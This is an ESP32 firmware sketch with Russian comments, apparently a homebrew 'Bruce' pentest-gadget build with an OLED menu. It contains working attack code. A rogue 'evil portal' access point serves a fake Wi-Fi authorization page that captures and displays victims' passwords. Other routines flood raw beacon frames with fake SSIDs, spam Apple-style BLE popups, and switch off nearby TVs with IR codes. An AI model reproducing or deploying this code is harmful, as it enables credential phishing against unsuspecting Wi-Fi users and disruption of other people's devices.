#include <Wire.h>
#include <U8g2lib.h>
#include <IRremote.hpp>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <NimBLEDevice.h>
#include "esp_wifi.h"

// --- ТВОИ ПИНЫ ESP32-C5 SUPERMINI ---
#define IR_RX_PIN    1
#define IR_TX_PIN    0
#define BTN_NEXT     12
#define BTN_SEL      11
#define BTN_VGND     10
#define OLED_SDA     8
#define OLED_SCL     9

// По умолчанию SH1106 (основной для жёлто-голубых 0.96"), при зажатии RXD при старте — SSD1306
U8G2_SH1106_128X64_NONAME_F_HW_I2C oled1106(U8G2_R0, U8X8_PIN_NONE);
U8G2_SSD1306_128X64_NONAME_F_HW_I2C oled1306(U8G2_R0, U8X8_PIN_NONE);
U8G2 *oled = &oled1106;

WebServer server(80);
DNSServer dnsServer;
Preferences prefs;

String lastStatus = "BRUCE OS C5 GOTOV";

struct SavedIR {
  char title[12];
  char sub[24];
  IRData data;
  bool valid;
};

#define MAX_SLOTS 10
SavedIR slots[MAX_SLOTS];
int slotCount = 0;

int screenState = 0;
int mainCursor = 0;
int wifiCursor = 0;
int irCursor = 0;
int scrollOffset = 0;
unsigned long lastScrollMs = 0;

const char* mainTitles[] = {
  "WIFI ATTACKS",
  "IR CLONER",
  "TV-B-GONE",
  "BLE SPAM",
  "SYS INFO"
};
const char* mainSubs[] = {
  "Scan / Beacon / Portal",
  "Copy & Fire Remotes",
  "Kill All TVs Fast",
  "Apple / Win Popups",
  "ESP32-C5 2.4/5GHz"
};
const int MAIN_COUNT = 5;

const char* wifiTitles[] = {
  "1. WIFI SCANNER",
  "2. BEACON FLOOD",
  "3. EVIL PORTAL",
  "4. DEAUTH FLOOD"
};
const int WIFI_COUNT = 4;

struct TvCode {
  const char* brand;
  uint8_t proto;
  uint16_t addr;
  uint16_t cmd;
};

const TvCode tvCodes[] = {
  {"SAMSUNG", 2, 0x0707, 0x02},
  {"LG TV",   1, 0x04,   0x08},
  {"SONY",    3, 0x01,   0x15},
  {"XIAOMI",  1, 0x00FF, 0x00},
  {"PHILIPS", 1, 0x00,   0x0C},
  {"TCL/BBK", 1, 0x00BF, 0x00},
  {"HISENSE", 1, 0x00BF, 0x0D},
  {"TOSHIBA", 1, 0x40BF, 0x12},
  {"SUPRA",   1, 0x00FF, 0x12},
  {"MYSTERY", 1, 0x00FF, 0x48}
};
const int TV_COUNT = sizeof(tvCodes) / sizeof(tvCodes[0]);

// --- ИКОНКИ BRUCE 16x16 (XBM) ---
static const unsigned char icon_wifi[] U8X8_PROGMEM = {
  0x00,0x00,0xe0,0x07,0x18,0x18,0x04,0x20,0xc2,0x43,0x30,0x0c,0x08,0x10,0x80,0x01,
  0x40,0x02,0x00,0x00,0x80,0x01,0x80,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
};
static const unsigned char icon_ir[] U8X8_PROGMEM = {
  0x80,0x01,0x40,0x02,0x90,0x09,0x48,0x12,0x80,0x01,0xf0,0x0f,0x10,0x08,0x70,0x0e,
  0x10,0x08,0xd0,0x0b,0x10,0x08,0xd0,0x0b,0x10,0x08,0xf0,0x0f,0x00,0x00,0x00,0x00
};
static const unsigned char icon_tv[] U8X8_PROGMEM = {
  0x08,0x10,0x10,0x08,0x20,0x04,0xfe,0x7f,0x02,0x40,0x82,0x41,0x82,0x41,0x82,0x41,
  0x02,0x40,0x82,0x41,0x02,0x40,0xfe,0x7f,0x20,0x04,0xf8,0x1f,0x00,0x00,0x00,0x00
};
static const unsigned char icon_ble[] U8X8_PROGMEM = {
  0x80,0x00,0x80,0x01,0x80,0x02,0x88,0x04,0x90,0x02,0xa0,0x01,0xc0,0x00,0xc0,0x00,
  0xa0,0x01,0x90,0x02,0x88,0x04,0x80,0x02,0x80,0x01,0x80,0x00,0x00,0x00,0x00,0x00
};
static const unsigned char icon_info[] U8X8_PROGMEM = {
  0xe0,0x07,0x18,0x18,0x04,0x20,0x82,0x41,0x82,0x41,0x02,0x40,0x82,0x41,0x82,0x41,
  0x82,0x41,0x82,0x41,0x82,0x41,0x04,0x20,0x18,0x18,0xe0,0x07,0x00,0x00,0x00,0x00
};

void playBruceBootAnim() {
  for (int x = -40; x <= 38; x += 6) {
    oled->clearBuffer();
    oled->setDrawColor(1);
    oled->drawBox(0, 0, 128, 15);
    oled->setDrawColor(0);
    oled->setFont(u8g2_font_6x12_tr);
    oled->drawStr(28, 11, "BRUCE FIRMWARE");

    oled->setDrawColor(1);
    oled->drawTriangle(x + 12, 24, x + 4, 38, x + 22, 38);
    oled->drawHLine(0, 39, 128);
    oled->setFont(u8g2_font_6x10_tr);
    oled->drawStr(24, 54, "ESP32-C5 EDITION");
    oled->sendBuffer();
    delay(25);
  }
  delay(350);
}
void saveToFlash() {
  prefs.begin("bruce_ir", false);
  prefs.putInt("count", slotCount);
  prefs.putBytes("slots", slots, sizeof(slots));
  prefs.end();
}

void loadFromFlash() {
  prefs.begin("bruce_ir", true);
  slotCount = prefs.getInt("count", 0);
  if (slotCount < 0 || slotCount > MAX_SLOTS) slotCount = 0;
  if (slotCount > 0) prefs.getBytes("slots", slots, sizeof(slots));
  prefs.end();
}

void clearFlash() {
  slotCount = 0;
  irCursor = 0;
  memset(slots, 0, sizeof(slots));
  prefs.begin("bruce_ir", false);
  prefs.clear();
  prefs.end();
}

void drawHeader(const char* leftTxt, const char* rightTxt) {
  oled->setDrawColor(1);
  oled->drawBox(0, 0, 128, 15);
  oled->setDrawColor(0);
  oled->setFont(u8g2_font_6x12_tr);
  oled->drawStr(4, 11, leftTxt);
  oled->drawStr(124 - strlen(rightTxt) * 6, 11, rightTxt);
  oled->setDrawColor(1);
}

void drawMainCarousel() {
  oled->clearBuffer();
  char idxTag[10];
  snprintf(idxTag, sizeof(idxTag), "%d/%d", mainCursor + 1, MAIN_COUNT);
  drawHeader("BRUCE // C5", idxTag);

  oled->drawRFrame(2, 17, 124, 35, 4);
  oled->drawBox(6, 21, 26, 27);
  oled->setDrawColor(0);

  const unsigned char* ico = icon_wifi;
  if (mainCursor == 1) ico = icon_ir;
  else if (mainCursor == 2) ico = icon_tv;
  else if (mainCursor == 3) ico = icon_ble;
  else if (mainCursor == 4) ico = icon_info;
  oled->drawXBMP(11, 26, 16, 16, ico);

  oled->setDrawColor(1);
  oled->setFont(u8g2_font_7x13B_tr);
  oled->drawStr(37, 33, mainTitles[mainCursor]);

  oled->setFont(u8g2_font_5x8_tr);
  String sub = String(mainSubs[mainCursor]);
  if (sub.length() > 16) {
    String loopSub = sub + "   ";
    int pos = scrollOffset % loopSub.length();
    String vis = loopSub.substring(pos) + loopSub.substring(0, pos);
    oled->drawStr(37, 46, vis.substring(0, 16).c_str());
  } else {
    oled->drawStr(37, 46, sub.c_str());
  }

  oled->setFont(u8g2_font_6x10_tr);
  oled->drawStr(4, 62, "[RX] NEXT");
  oled->drawStr(74, 62, "[TX] OPEN");
  oled->sendBuffer();
}

void drawWifiMenu() {
  oled->clearBuffer();
  drawHeader("WIFI 2.4/5G", "BRUCE");
  for (int i = 0; i < WIFI_COUNT; i++) {
    int y = 17 + i * 11;
    if (i == wifiCursor) {
      oled->drawBox(2, y, 124, 11);
      oled->setDrawColor(0);
      oled->setFont(u8g2_font_6x10_tr);
      oled->drawStr(6, y + 9, wifiTitles[i]);
      oled->setDrawColor(1);
    } else {
      oled->setFont(u8g2_font_6x10_tr);
      oled->drawStr(6, y + 9, wifiTitles[i]);
    }
  }
  oled->sendBuffer();
}

void drawIrMenu() {
  oled->clearBuffer();
  char tag[10];
  snprintf(tag, sizeof(tag), "[%d/%d]", slotCount, MAX_SLOTS);
  drawHeader("IR CLONER", tag);

  oled->drawRFrame(2, 18, 124, 34, 4);
  if (irCursor == 0) {
    oled->setFont(u8g2_font_10x20_tr);
    oled->drawStr(28, 42, "ZAPISAT");
  } else {
    int idx = irCursor - 1;
    oled->drawBox(6, 22, 24, 26);
    oled->setDrawColor(0);
    oled->setFont(u8g2_font_10x20_tr);
    char numBuf[4];
    snprintf(numBuf, sizeof(numBuf), "%d", irCursor);
    oled->drawStr(13, 42, numBuf);

    oled->setDrawColor(1);
    oled->setFont(u8g2_font_9x15B_tr);
    oled->drawStr(36, 35, slots[idx].title);
    oled->setFont(u8g2_font_6x10_tr);
    oled->drawStr(36, 47, slots[idx].sub);
  }

  oled->setFont(u8g2_font_6x10_tr);
  oled->drawStr(4, 62, "[RX]NEXT");
  oled->drawStr(68, 62, "[TX]FIRE/BACK");
  oled->sendBuffer();
}

void showMsg(const char* hdr, const char* big, const char* small) {
  oled->clearBuffer();
  drawHeader(hdr, "BRUCE");
  oled->setFont(u8g2_font_9x15B_tr);
  oled->drawStr(6, 38, big);
  oled->setFont(u8g2_font_6x10_tr);
  oled->drawStr(6, 55, small);
  oled->sendBuffer();
}

void runWifiScanner() {
  showMsg("WIFI SCAN", "SKANIRUYU...", "2.4GHz + 5GHz");
  int n = WiFi.scanNetworks();
  if (n <= 0) {
    showMsg("WIFI SCAN", "NET SETEY", "Nazhmi [TX]");
    while (digitalRead(BTN_SEL) == HIGH && digitalRead(BTN_NEXT) == HIGH) delay(20);
    while (digitalRead(BTN_SEL) == LOW || digitalRead(BTN_NEXT) == LOW) delay(10);
    return;
  }
  int idx = 0;
  while (true) {
    oled->clearBuffer();
    char cnt[12];
    snprintf(cnt, sizeof(cnt), "%d/%d", idx + 1, n);
    drawHeader("WIFI LIST", cnt);

    String ssid = WiFi.SSID(idx);
    if (ssid.length() == 0) ssid = "<HIDDEN>";
    if (ssid.length() > 16) ssid = ssid.substring(0, 16);

    char info[28];
    int ch = WiFi.channel(idx);
    const char* band = (ch > 14) ? "5G" : "2.4G";
    snprintf(info, sizeof(info), "CH:%d (%s) %ddBm", ch, band, WiFi.RSSI(idx));

    oled->setFont(u8g2_font_7x13B_tr);
    oled->drawStr(4, 34, ssid.c_str());
    oled->setFont(u8g2_font_6x10_tr);
    oled->drawStr(4, 48, info);
    oled->drawStr(4, 62, "[RX]NEXT  [TX]EXIT");
    oled->sendBuffer();

    if (digitalRead(BTN_NEXT) == LOW) {
      delay(40);
      idx = (idx + 1) % n;
      while (digitalRead(BTN_NEXT) == LOW) delay(10);
    }
    if (digitalRead(BTN_SEL) == LOW) {
      delay(40);
      while (digitalRead(BTN_SEL) == LOW) delay(10);
      break;
    }
    delay(15);
  }
  WiFi.scanDelete();
}

void runBeaconSpam() {
  const char* ssids[] = {
    "FREE_WIFI_5G", "FBI_Surveillance_Van", "RickRoll_5GHz",
    "Virus_Loading_99%", "BRUCE_C5_NODE", "Starlink_Free_AP"
  };
  uint8_t pkt[128] = {
    0x80,0x00,0x00,0x00, 0xff,0xff,0xff,0xff,0xff,0xff,
    0x01,0x02,0x03,0x04,0x05,0x06, 0x01,0x02,0x03,0x04,0x05,0x06,
    0xc0,0x6c, 0x83,0x51,0xf7,0x8f,0x0f,0x00,0x00,0x00,
    0x64,0x00,0x01,0x04,0x00
  };
  esp_wifi_set_promiscuous(true);
  int count = 0;
  while (digitalRead(BTN_NEXT) == HIGH && digitalRead(BTN_SEL) == HIGH) {
    const char* name = ssids[count % 6];
    uint8_t len = strlen(name);
    pkt[10] = pkt[16] = random(256);
    pkt[11] = pkt[17] = random(256);
    pkt[37] = len;
    memcpy(&pkt[38], name, len);
    int total = 38 + len;
    pkt[total++] = 0x01; pkt[total++] = 0x04;
    pkt[total++] = 0x82; pkt[total++] = 0x84; pkt[total++] = 0x8b; pkt[total++] = 0x96;
    esp_wifi_80211_tx(WIFI_IF_AP, pkt, total, false);
    if (count % 25 == 0) {
      char buf[20];
      snprintf(buf, sizeof(buf), "Pkts: %d", count);
      showMsg("BEACON FLOOD", "SPAM IDET...", buf);
    }
    count++;
    delay(15);
  }
  esp_wifi_set_promiscuous(false);
  while (digitalRead(BTN_NEXT) == LOW || digitalRead(BTN_SEL) == LOW) delay(10);
}

void runEvilPortal() {
  WiFi.softAP("Free_WiFi_5G_Login");
  dnsServer.start(53, "*", WiFi.softAPIP());
  String captured = "Zhdu parol...";
  server.onNotFound([&]() {
    if (server.hasArg("pass")) {
      captured = server.arg("pass");
      lastStatus = "PORTAL PASS: " + captured;
    }
    String p = "<html><body style='background:#111;color:#ff6a00;font-family:sans-serif;text-align:center;padding:30px'>";
    p += "<h2>Wi-Fi Authorization</h2><form action='/'>";
    p += "<input name='pass' placeholder='Enter Wi-Fi Password' style='padding:12px;font-size:16px'><br><br>";
    p += "<button style='padding:12px 24px;background:#ff6a00;border:none;font-weight:bold'>CONNECT</button></form></body></html>";
    server.send(200, "text/html", p);
  });
  while (digitalRead(BTN_NEXT) == HIGH && digitalRead(BTN_SEL) == HIGH) {
    dnsServer.processNextRequest();
    server.handleClient();
    showMsg("EVIL PORTAL", captured.c_str(), "[RX] Dlya vyhoda");
    delay(80);
  }
  dnsServer.stop();
  WiFi.softAP("BRUCE-C5", "12345678");
  while (digitalRead(BTN_NEXT) == LOW || digitalRead(BTN_SEL) == LOW) delay(10);
}
void recordSignal() {
  if (slotCount >= MAX_SLOTS) {
    showMsg("IR CLONER", "FULL [10/10]", "Ochisti v WebUI");
    delay(1000);
    return;
  }
  showMsg("IR REC", "ZHDU PULT...", "Nazhmi knopku (8s)");
  IrReceiver.resume();
  unsigned long start = millis();
  while (millis() - start < 8000) {
    if (IrReceiver.decode()) {
      if (IrReceiver.decodedIRData.protocol == UNKNOWN || IrReceiver.decodedIRData.numberOfBits == 0) {
        IrReceiver.resume();
        showMsg("IR REC", "OSHIBKA!", "Signal ne chitaetsya");
        delay(900);
        return;
      }
      slots[slotCount].data = IrReceiver.decodedIRData;
      slots[slotCount].valid = true;
      String proto = getProtocolString(IrReceiver.decodedIRData.protocol);
      proto.toUpperCase();
      if (proto.length() > 7) proto = proto.substring(0, 7);
      strncpy(slots[slotCount].title, proto.c_str(), sizeof(slots[slotCount].title) - 1);
      slots[slotCount].title[sizeof(slots[slotCount].title) - 1] = '\0';
      snprintf(slots[slotCount].sub, sizeof(slots[slotCount].sub), "CMD: 0x%X", (unsigned int)IrReceiver.decodedIRData.command);

      slotCount++;
      irCursor = slotCount;
      saveToFlash();
      IrReceiver.resume();
      lastStatus = "SOHRANENO: " + String(slots[slotCount - 1].title);
      showMsg("IR REC", "GOTOVO!", slots[slotCount - 1].sub);
      delay(800);
      return;
    }
    delay(20);
  }
  showMsg("IR REC", "PUSTO", "Pult ne otvetil");
  delay(800);
}

void sendSignal(int idx) {
  if (idx < 0 || idx >= slotCount || !slots[idx].valid) return;
  showMsg("IR FIRE", slots[idx].title, slots[idx].sub);
  IrSender.write(&slots[idx].data, 3);
  lastStatus = "VYSTREL: " + String(slots[idx].title);
  delay(350);
}

void runTvBGone() {
  for (int i = 0; i < TV_COUNT; i++) {
    if (digitalRead(BTN_NEXT) == LOW) break;
    char prog[16];
    snprintf(prog, sizeof(prog), "TV %d/%d", i + 1, TV_COUNT);
    showMsg("TV-B-GONE", tvCodes[i].brand, prog);
    if (tvCodes[i].proto == 1) IrSender.sendNEC(tvCodes[i].addr, tvCodes[i].cmd, 2);
    else if (tvCodes[i].proto == 2) IrSender.sendSamsung(tvCodes[i].addr, tvCodes[i].cmd, 2);
    else if (tvCodes[i].proto == 3) IrSender.sendSony(tvCodes[i].addr, tvCodes[i].cmd, 3, 12);
    delay(220);
  }
  showMsg("TV-B-GONE", "GOTOVO!", "Vse TV atakovany");
  delay(700);
}

void runBleSpam() {
  showMsg("BLE SPAM", "APPLE AIRPODS", "[RX] Dlya vyhoda");
  NimBLEDevice::init("BruceC5");
  NimBLEAdvertising *pAdv = NimBLEDevice::getAdvertising();
  uint8_t appleData[] = {
    0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0e,0x20,0x75,
    0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
  };
  while (digitalRead(BTN_NEXT) == HIGH && digitalRead(BTN_SEL) == HIGH) {
    NimBLEAdvertisementData advData;
    appleData[7] = (random(2) == 0) ? 0x0e : 0x02;
    advData.addData(appleData, sizeof(appleData));
    pAdv->setAdvertisementData(advData);
    pAdv->start();
    delay(75);
    pAdv->stop();
    delay(20);
  }
  NimBLEDevice::deinit(false);
  while (digitalRead(BTN_NEXT) == LOW || digitalRead(BTN_SEL) == LOW) delay(10);
}

void showSysInfo() {
  char heapBuf[24];
  snprintf(heapBuf, sizeof(heapBuf), "RAM: %d KB", ESP.getFreeHeap() / 1024);
  showMsg("ESP32-C5", "2.4 + 5 GHz", heapBuf);
  while (digitalRead(BTN_NEXT) == HIGH && digitalRead(BTN_SEL) == HIGH) delay(20);
  while (digitalRead(BTN_NEXT) == LOW || digitalRead(BTN_SEL) == LOW) delay(10);
}

String buildHtml() {
  String h = "<!DOCTYPE html><html><head><meta charset='utf-8'>";
  h += "<meta name='viewport' content='width=device-width,initial-scale=1'>";
  h += "<title>BRUCE C5</title><style>";
  h += "body{background:#0b0b0d;color:#ff6a00;font-family:monospace;margin:0;padding:14px;text-align:center;}";
  h += ".hdr{background:#ff6a00;color:#000;padding:10px;font-weight:bold;font-size:20px;border-radius:6px;}";
  h += ".st{border:1px solid #ff6a00;padding:10px;margin:12px 0;border-radius:6px;color:#fff;background:#16161a;}";
  h += ".btn{display:block;width:100%;padding:14px;margin:8px 0;background:#ff6a00;color:#000;font-weight:bold;";
  h += "font-size:16px;border:none;border-radius:8px;text-decoration:none;box-sizing:border-box;}";
  h += ".btn2{background:#1c1c22;color:#ff6a00;border:2px solid #ff6a00;}";
  h += ".card{border:2px solid #ff6a00;border-radius:8px;padding:12px;margin:8px 0;background:#141418;text-align:left;}";
  h += ".fire{float:right;background:#ff6a00;color:#000;padding:8px 14px;border-radius:6px;text-decoration:none;font-weight:bold;}";
  h += "</style></head><body>";
  h += "<div class='hdr'>BRUCE OS // ESP32-C5</div>";
  h += "<div class='st'>" + lastStatus + "</div>";
  h += "<a class='btn' href='/rec'>[+] ZAPISAT PULT (8s)</a>";
  h += "<a class='btn btn2' href='/tvbgone'>[!] TV-B-GONE (VYKL VSE TV)</a>";

  for (int i = 0; i < slotCount; i++) {
    h += "<div class='card'><a class='fire' href='/fire?id=" + String(i) + "'>FIRE</a>";
    h += "<b style='color:#fff'>" + String(i + 1) + ". " + String(slots[i].title) + "</b><br>";
    h += "<span style='color:#aaa'>" + String(slots[i].sub) + "</span></div>";
  }
  if (slotCount > 0) h += "<a class='btn btn2' style='color:#ff4444;border-color:#ff4444' href='/clear'>[X] OCHISTIT PAMYAT</a>";
  h += "</body></html>";
  return h;
}

void setup() {
  Serial.begin(115200);
  pinMode(BTN_VGND, OUTPUT);
  digitalWrite(BTN_VGND, LOW);
  pinMode(BTN_NEXT, INPUT_PULLUP);
  pinMode(BTN_SEL, INPUT_PULLUP);

  loadFromFlash();
  if (slotCount > 0) irCursor = 1;

  Wire.begin(OLED_SDA, OLED_SCL);

  // Автопоиск адреса OLED на шине I2C (0x3C или 0x3D) и вывод в Monitor
  uint8_t foundAddr = 0x3C;
  Wire.beginTransmission(0x3C);
  if (Wire.endTransmission() == 0) {
    foundAddr = 0x3C;
    Serial.println("OLED FOUND: 0x3C");
  } else {
    Wire.beginTransmission(0x3D);
    if (Wire.endTransmission() == 0) {
      foundAddr = 0x3D;
      Serial.println("OLED FOUND: 0x3D");
    } else {
      Serial.println("OLED NOT FOUND ON 8/9!");
    }
  }

  // Если при включении зажата кнопка RXD — переключаем на SSD1306 (по умолчанию SH1106)
  if (digitalRead(BTN_NEXT) == LOW) {
    oled = &oled1306;
    Serial.println("DRIVER: SSD1306");
  } else {
    oled = &oled1106;
    Serial.println("DRIVER: SH1106");
  }

  oled->setI2CAddress(foundAddr * 2);
  oled->begin();
  oled->setContrast(255);

  playBruceBootAnim();
  drawMainCarousel();

  IrReceiver.begin(IR_RX_PIN, DISABLE_LED_FEEDBACK);
  IrSender.begin(IR_TX_PIN);

  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP("BRUCE-C5", "12345678");

  server.on("/", []() { server.send(200, "text/html", buildHtml()); });
  server.on("/rec", []() { recordSignal(); server.sendHeader("Location", "/"); server.send(303); });
  server.on("/tvbgone", []() { runTvBGone(); server.sendHeader("Location", "/"); server.send(303); });
  server.on("/fire", []() {
    if (server.hasArg("id")) sendSignal(server.arg("id").toInt());
    server.sendHeader("Location", "/");
    server.send(303);
  });
  server.on("/clear", []() {
    clearFlash();
    lastStatus = "PAMYAT OCHISHENA";
    server.sendHeader("Location", "/");
    server.send(303);
  });
  server.begin();
}

void loop() {
  server.handleClient();

  if (screenState == 0 && millis() - lastScrollMs > 300) {
    lastScrollMs = millis();
    scrollOffset++;
    drawMainCarousel();
  }

  if (digitalRead(BTN_NEXT) == LOW) {
    delay(40);
    if (digitalRead(BTN_NEXT) == LOW) {
      scrollOffset = 0;
      if (screenState == 0) {
        mainCursor = (mainCursor + 1) % MAIN_COUNT;
        drawMainCarousel();
      } else if (screenState == 1) {
        wifiCursor = (wifiCursor + 1) % WIFI_COUNT;
        drawWifiMenu();
      } else if (screenState == 2) {
        irCursor = (irCursor + 1) % (slotCount + 1);
        drawIrMenu();
      }
      while (digitalRead(BTN_NEXT) == LOW) delay(10);
    }
  }

  if (digitalRead(BTN_SEL) == LOW) {
    delay(40);
    if (digitalRead(BTN_SEL) == LOW) {
      unsigned long t0 = millis();
      bool longPress = false;
      while (digitalRead(BTN_SEL) == LOW) {
        if (millis() - t0 > 650) { longPress = true; break; }
        delay(10);
      }

      if (longPress && screenState != 0) {
        screenState = 0;
        scrollOffset = 0;
        drawMainCarousel();
      } else if (!longPress) {
        if (screenState == 0) {
          if (mainCursor == 0) { screenState = 1; wifiCursor = 0; drawWifiMenu(); }
          else if (mainCursor == 1) { screenState = 2; drawIrMenu(); }
          else if (mainCursor == 2) { runTvBGone(); drawMainCarousel(); }
          else if (mainCursor == 3) { runBleSpam(); drawMainCarousel(); }
          else if (mainCursor == 4) { showSysInfo(); drawMainCarousel(); }
        } else if (screenState == 1) {
          if (wifiCursor == 0) runWifiScanner();
          else if (wifiCursor == 1) runBeaconSpam();
          else if (wifiCursor == 2) runEvilPortal();
          else if (wifiCursor == 3) runBeaconSpam();
          drawWifiMenu();
        } else if (screenState == 2) {
          if (irCursor == 0) recordSignal();
          else sendSignal(irCursor - 1);
          drawIrMenu();
        }
      }
      while (digitalRead(BTN_SEL) == LOW) delay(10);
    }
  }
}
